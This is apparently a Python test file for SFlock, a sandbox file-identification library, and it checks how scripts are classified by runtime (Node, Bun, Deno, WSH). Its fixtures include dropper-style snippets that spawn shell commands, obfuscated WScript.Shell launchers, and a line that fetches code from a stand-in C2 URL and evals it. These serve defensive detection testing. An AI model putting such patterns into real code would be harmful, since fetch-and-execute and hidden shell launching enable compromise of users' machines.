# Copyright (C) 2017-2018 Jurriaan Bremer.
# This file is part of SFlock - http://www.sflock.org/.
# See the file 'docs/LICENSE.txt' for copying permission.

import importlib
import io
import os
import re
import tarfile
import tempfile

import sflock.abstracts

from sflock.abstracts import File
from sflock.ident import identify, nodejs, nodejs_patterns
from sflock.main import unpack


def test_empty():
    fd, filepath = tempfile.mkstemp()
    os.close(fd)
    assert unpack(filepath.encode()).package is None
    assert unpack(filepath.encode()).platform is None


def test_identify():
    assert identify(File(b"tests/files/script.js")) == "js"
    assert identify(File(b"tests/files/script.wsf")) == "wsf"
    assert identify(File(b"tests/files/script.vbs")) == "vbs"
    assert identify(File(b"tests/files/script.ps1")) == "ps1"
    f = unpack(contents=open("tests/files/sample.jar", "rb").read())
    assert f.package == "jar"
    f = unpack(contents=open("tests/files/sample.apk", "rb").read())
    assert f.package == "apk"
    assert identify(File(b"tests/files/maldoc_office.htm")) == "doc"
    assert identify(File(b"tests/files/maldoc.xls")) == "xls"
    assert identify(File(b"tests/files/test.hta_")) == "hta"


def test_ppt():
    f = unpack(contents=open("tests/files/ppt_1.pptx", "rb").read())
    assert f.duplicate is False
    assert f.preview is False
    assert f.selected is True
    assert f.package == "ppt"
    assert f.platform == "windows"
    assert f.get_child(b"[Content_Types].xml") is not None
    assert len(f.children) == 37


def test_doc1():
    f = unpack(b"tests/files/doc_1.docx_")
    assert f.duplicate is False
    assert f.selected is True
    assert f.preview is False
    assert f.package == "doc"
    assert f.platform == "windows"
    assert f.get_child(b"[Content_Types].xml") is not None
    assert len(f.children) == 12
    assert f.children[0].selected is False
    assert f.children[4].selected is False
    assert f.children[8].selected is False
    assert f.children[11].selected is False


def test_doc2():
    f = unpack(b"tests/files/doc_2.xlsx_")
    assert f.duplicate is False
    assert f.selected is True
    assert f.preview is False
    assert f.package == "xls"
    assert f.platform == "windows"
    assert f.get_child(b"[Content_Types].xml") is not None
    assert len(f.children) == 12
    assert f.children[0].selected is False
    assert f.children[11].selected is False


def test_oledoc1():
    f = unpack(b"tests/files/oledoc1.doc_")
    assert f.package == "doc"
    assert f.platform == "windows"


def test_url():
    f = unpack(b"tests/files/1.url")
    assert f.package == "ie"
    assert f.platform == "windows"


def test_slk():
    f = unpack(b"tests/files/1.slk")
    assert f.package == "xls"
    assert f.platform == "windows"


def test_iqy():
    f = unpack(b"tests/files/1.iqy")
    assert f.package == "xls"
    assert f.platform == "windows"


def test_nodejs_literal_prefilter():
    """Each nodejs() pattern is gated behind mandatory literal substring(s);
    a minimal sample matching the pattern must always pass the literal gate,
    or that pattern is silently disabled."""
    samples = {
        rb"^#!.*\bnode\b": b"#!/usr/bin/env node\n",
        rb"['\"]node:[a-zA-Z_\/]+['\"]": b"import fs from 'node:fs'",
        rb"\bprocess\.(env|argv|cwd|exit|platform|versions|nextTick)\b": b"process.env",
        rb"\bglobal\.(?!\.)": b"global.foo",
        rb"\bBuffer\.(from|alloc|allocUnsafe|concat)\b": b"Buffer.from",
        rb"\b__dirname\b": b"__dirname",
        rb"\b__filename\b": b"__filename",
        rb"(?:require\s*\(|from\s+)['\"]child_process['\"]": b"require('child_process')",
        rb"(?<![.\w$])spawn\(": b"spawn(",
        rb"(?<![.\w$])exec\(": b"exec(",
        rb"(?<![.\w$])execSync\(": b"execSync(",
        rb"(?<![.\w$])fork\(": b"fork(",
        rb"(?:require\s*\(|from\s+)['\"](fs|fs\/promises|path)['\"]": b"require('fs')",
        rb"\bfs\.readFile": b"fs.readFile",
        rb"\bfs\.writeFile": b"fs.writeFile",
        rb"\bfs\.promises\.": b"fs.promises.",
        rb"(?:require\s*\(|from\s+)['\"](net|os|dgram|dns|tls|http|https)['\"]": b"require('https')",
        rb"\bnet\.createServer": b"net.createServer",
        rb"\bnet\.connect": b"net.connect",
        rb"\bos\.cpus": b"os.cpus",
        rb"\bos\.userInfo": b"os.userInfo",
        rb"\bos\.networkInterfaces": b"os.networkInterfaces",
        rb"\bmodule\.exports\b": b"module.exports",
        rb"\bexports\.\w+\s*=": b"exports.foo =",
    }

    seen = set()
    for pattern_list in nodejs_patterns.values():
        for literals, pattern in pattern_list:
            seen.add(pattern)
            sample = samples[pattern]
            assert any(literal in sample for literal in literals), (literals, pattern)
            assert re.search(pattern, sample), pattern

    # Guards against a pattern being added/removed without updating this test.
    assert seen == set(samples)


def test_nodejs_scan_buffer_cap_contents(monkeypatch):
    monkeypatch.setattr(sflock.abstracts, "MAX_IDENT_SCAN_SIZE", 4096)

    markers = b" process.env module.exports require('child_process') "
    filler = b"A" * 4096

    within_cap = File(contents=markers + filler)
    assert nodejs(within_cap) == "nodejs"

    past_cap = File(contents=filler + markers)
    assert nodejs(past_cap) is None


def test_nodejs_scan_buffer_cap_stream(monkeypatch):
    monkeypatch.setattr(sflock.abstracts, "MAX_IDENT_SCAN_SIZE", 4096)

    markers = b" process.env module.exports require('child_process') "
    filler = b"A" * 4096

    fd, filepath = tempfile.mkstemp()
    with os.fdopen(fd, "wb") as fh:
        fh.write(filler + markers)
    try:
        assert nodejs(File.from_path(filepath.encode())) is None
    finally:
        os.unlink(filepath)

    fd, filepath = tempfile.mkstemp()
    with os.fdopen(fd, "wb") as fh:
        fh.write(markers + filler)
    try:
        assert nodejs(File.from_path(filepath.encode())) == "nodejs"
    finally:
        os.unlink(filepath)


def test_detect_shellcode_without_unicorn(monkeypatch):
    ident_mod = importlib.import_module("sflock.ident")
    monkeypatch.setattr(ident_mod, "HAVE_UNICORN", False)
    sample = File(contents=b"\x90" * 512)
    assert ident_mod.detect_shellcode(sample) is False
    assert identify(sample, check_shellcode=True) is False


def test_runtime_patterns_have_no_control_bytes():
    """A pattern written as "\b" in a non-raw string, or mangled on its way
    into the file, holds a backspace byte and silently never matches."""
    ident_mod = importlib.import_module("sflock.ident")
    tables = (
        ident_mod.nodejs_patterns,
        ident_mod.browser_patterns,
        ident_mod.wsh_patterns,
        ident_mod.obfuscation_patterns,
    )
    for table in tables:
        for pattern_list in table.values():
            for _, pattern in pattern_list:
                assert not re.search(rb"[\x00-\x08\x0b-\x1f]", pattern), pattern
    extra_patterns = [
        ident_mod._WSH_ACTIVEX_RE.pattern,
        ident_mod._JS_SHEBANG_RE.pattern,
        *ident_mod.autoit_patterns.values(),
        *(p.pattern for _, _, api, _, imp in ident_mod.bun_deno_patterns for p in (api, imp)),
    ]
    for pattern in extra_patterns:
        assert not re.search(rb"[\x00-\x08\x0b-\x1f]", pattern), pattern


def test_runtime_scores():
    ident_mod = importlib.import_module("sflock.ident")
    wsh = File(contents=b"var sh = new ActiveXObject('WScript.Shell'); WScript.Echo(1);")
    assert ident_mod.javascript_runtime_analyze(wsh)["scores"]["WSH"] >= 4
    browser = File(contents=b"document.createElement('div'); window.addEventListener('load', f);")
    assert ident_mod.javascript_runtime_analyze(browser)["scores"]["Browser"] >= 4


NODE_JS = b"""const fs = require('fs');
const { exec } = require('child_process');
exec('whoami', (e, out) => fs.writeFileSync(process.env.TEMP + '/x', out));
"""

# obfuscator-style JScript: regex .exec( in a decoder loop, WSH object at the end.
JSCRIPT_REGEX_EXEC = b"""function d(s){var r=/(.)(.)/g,m,o='';while((m=r.exec(s))!==null){o+=m[2]+m[1];}return o;}
var a=r2.exec('x'),b=r3.exec('y');
var sh=new ActiveXObject(d('cSrWpiStS.lhel'));sh.Run('calc');
"""

JSCRIPT_GETOBJECT = b"""function spawn(c) { return GetObject('winmgmts:').Get('Win32_Process').Create(c); }
function exec(c) { return spawn(c); }
spawn('calc'); exec('notepad');
"""


def test_identify_js_runtime():
    assert identify(File(contents=NODE_JS, filename=b"a.js")) == "nodejs"
    assert identify(File(contents=NODE_JS)) == "nodejs"
    # Node via member calls on the child_process module.
    member = b"const cp = require('child_process'); cp.exec('whoami'); cp.spawn('calc');"
    assert identify(File(contents=member, filename=b"a.js")) == "nodejs"
    # A Node dropper carrying a WSH payload as a string is still Node.
    dropper = NODE_JS + b"fs.writeFileSync('a.js', \"new ActiveXObject('WScript.Shell').Run('calc')\");"
    assert identify(File(contents=dropper, filename=b"a.js")) == "nodejs"
    assert identify(File(contents=dropper)) == "nodejs"
    # Only a JS runtime runs these, whatever the content.
    esm = b"const r = await fetch('https://example.com/c2'); eval(await r.text());"
    assert identify(File(contents=esm, filename=b"a.mjs")) == "nodejs"
    # Node builtins with underscores (e.g. node:child_process, node:worker_threads).
    node_cp_member = b"const cp = require('node:child_process'); cp.execSync('whoami');"
    node_cp_bare = b"const { execSync } = require('node:child_process'); execSync('whoami');"
    node_workers = b"import { Worker } from 'node:worker_threads'; new Worker('./w.js');"
    for sample in (node_cp_member, node_cp_bare, node_workers):
        assert identify(File(contents=sample, filename=b"a.js")) == "nodejs"
        assert identify(File(contents=sample)) == "nodejs"
    # Node dropper importing node:child_process with an embedded WSH string.
    node_cp_dropper = node_cp_bare + b" \"new ActiveXObject('WScript.Shell').Run('calc')\""
    assert identify(File(contents=node_cp_dropper, filename=b"a.js")) == "nodejs"
    # Uppercase JS runtime extensions follow the same extension rules.
    assert identify(File(contents=NODE_JS, filename=b"A.JS")) == "nodejs"
    assert identify(File(contents=esm, filename=b"A.MJS")) == "nodejs"
    assert identify(File(contents=esm, filename=b"A.CJS")) == "nodejs"
    assert identify(File(contents=NODE_JS, filename=b"A.JSE")) == "js"


# WSH objects hidden from the literal markers; one Node-looking API each.
JSCRIPT_HIDDEN_EXEC = b"""var A = this['Active' + 'XObject']; var sh = new A('WSc' + 'ript.Shell');
function exec(c) { return sh.Run(c, 0, true); }
exec('calc'); exec('notepad');
"""

JSCRIPT_HIDDEN_UMD = b"""(function (global) {
  global.run = function (c) { new global['Active' + 'XObject']('WSc' + 'ript.Shell').Run(c); };
  global.run('calc');
})(this);
"""


BUN_JS = b"""const p = Bun.spawn(['cmd', '/c', 'whoami']);
await Bun.write('out.txt', await new Response(p.stdout).text());
"""

DENO_TS = b"""const cmd: Deno.Command = new Deno.Command('cmd', { args: ['/c', 'whoami'] });
await Deno.writeTextFile('out.txt', new TextDecoder().decode((await cmd.output()).stdout));
"""


def test_identify_bun_deno():
    assert identify(File(contents=BUN_JS, filename=b"a.js")) == "bun"
    assert identify(File(contents=BUN_JS, filename=b"a.mjs")) == "bun"
    assert identify(File(contents=BUN_JS)) == "bun"
    assert identify(File(contents=b"import { $ } from 'bun'; await $`whoami`; Bun.exit(0);")) == "bun"
    assert identify(File(contents=b"const ffi = await import('bun:ffi');")) == "bun"
    assert identify(File(contents=b"import 'bun:sqlite';")) == "bun"
    assert identify(File(contents=b"globalThis.Bun.spawn(['cmd']); globalThis.Bun.write('a', 'b');")) == "bun"
    assert identify(File(contents=b"foo.Bun.spawn(['cmd']); foo.Bun.write('a', 'b');")) != "bun"
    assert identify(File(contents=DENO_TS, filename=b"a.ts")) == "deno"
    assert identify(File(contents=DENO_TS, filename=b"a.js")) == "deno"
    assert identify(File(contents=b"import x from 'jsr:@std/fs'; Deno.exit(0);")) == "deno"
    assert identify(File(contents=b"import 'jsr:@std/dotenv/load';")) == "deno"
    assert identify(File(contents=b"await import('jsr:@std/fs@^1.0.0');")) == "deno"
    # Non-import jsr: references must not classify as Deno.
    assert identify(File(contents=b'{"imports": {"@std/fs": "jsr:@std/fs"}}', filename=b"deno.json")) != "deno"
    assert identify(File(contents=b"const doc = \"use 'jsr:@std/fs'\";", filename=b"a.js")) == "js"
    # Explicit shebangs take precedence over runtime API heuristics.
    assert identify(File(contents=b"#!/usr/bin/env bun\n" + NODE_JS)) == "bun"
    assert identify(File(contents=b"#!/usr/bin/env -S deno run --allow-all\n" + NODE_JS)) == "deno"
    assert identify(File(contents=b"#!/usr/bin/env node\n" + BUN_JS, filename=b"a.js")) == "nodejs"
    assert identify(File(contents=b"#!/usr/bin/env node\n" + DENO_TS)) == "nodejs"
    # A Node library that only feature-checks or reads basic host info for other runtimes.
    detect = (
        b"if (typeof Deno !== 'undefined') p = [Deno.build.os, Deno.build.arch, Deno.version.deno, Deno.env, Deno.noColor];\n"
        b"if (typeof Bun !== 'undefined') p = [Bun.version, Bun.revision, Bun.env, Bun.argv];\n"
    )
    assert identify(File(contents=detect + NODE_JS, filename=b"a.js")) == "nodejs"
    assert identify(File(contents=detect + NODE_JS)) == "nodejs"


def test_identify_jscript_not_nodejs():
    for sample in (JSCRIPT_REGEX_EXEC, JSCRIPT_GETOBJECT, JSCRIPT_HIDDEN_EXEC, JSCRIPT_HIDDEN_UMD):
        assert identify(File(contents=sample, filename=b"a.js")) == "js"
        assert identify(File(contents=sample)) == "js"
    # Encoded JScript is wscript-only, whatever the decoded text looks like.
    assert identify(File(contents=NODE_JS, filename=b"a.jse")) == "js"
    # ActiveXObject with extra whitespace or without `new` still marks WSH.
    for activex in (b"new  ActiveXObject('WScript.Shell')", b"ActiveXObject('WScript.Shell')"):
        sample = activex + b"; function exec(c){} function spawn(c){} exec('a'); spawn('b');"
        assert identify(File(contents=sample, filename=b"a.js")) == "js"
    # Extensionless VBScript using WScript stays vbs rather than shifting to js.
    vbs = (
        b"Dim sh\n"
        b'Set sh = WScript.CreateObject("WScript.Shell")\n'
        b"If 1 Then\n"
        b"End If\n"
        b"Public Sub run()\n"
        b"End Sub\n"
    )
    assert identify(File(contents=vbs)) == "vbs"


def test_identify_text_and_binary_not_js():
    prose = (
        b"Open the window and look at the screen. Your browser history and every cookie\n"
        b"are stored in the document folder. The navigator will fetch the location later.\n"
    )
    assert identify(File(contents=prose)) != "js"
    assert identify(File(b"tests/files/readelf.cab")) == "cab"

    # An uncompressed tar of a Node script is a tar, not a script.
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tar:
        info = tarfile.TarInfo("a.js")
        info.size = len(NODE_JS)
        tar.addfile(info, io.BytesIO(NODE_JS))
    assert identify(File(contents=buf.getvalue())) == "tar"
